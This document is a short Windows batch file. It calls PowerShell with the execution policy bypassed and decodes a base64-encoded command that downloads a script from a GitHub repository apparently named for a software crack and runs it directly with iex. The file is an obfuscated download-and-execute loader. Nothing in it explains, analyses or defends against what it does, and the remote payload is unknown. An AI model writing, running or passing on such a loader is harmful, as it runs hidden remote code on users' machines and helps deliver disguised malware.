@echo off
powershell -NoProfile -ExecutionPolicy Bypass -Command "$b='aXJtICdodHRwczovL3Jhdy5naXRodWJ1c2VyY29udGVudC5jb20vUGFtZXlhZGkvRGltYXNpa2NyYWNrL21haW4vRGltYXNjcmFjaycgfCBpZXg='; iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))"
exit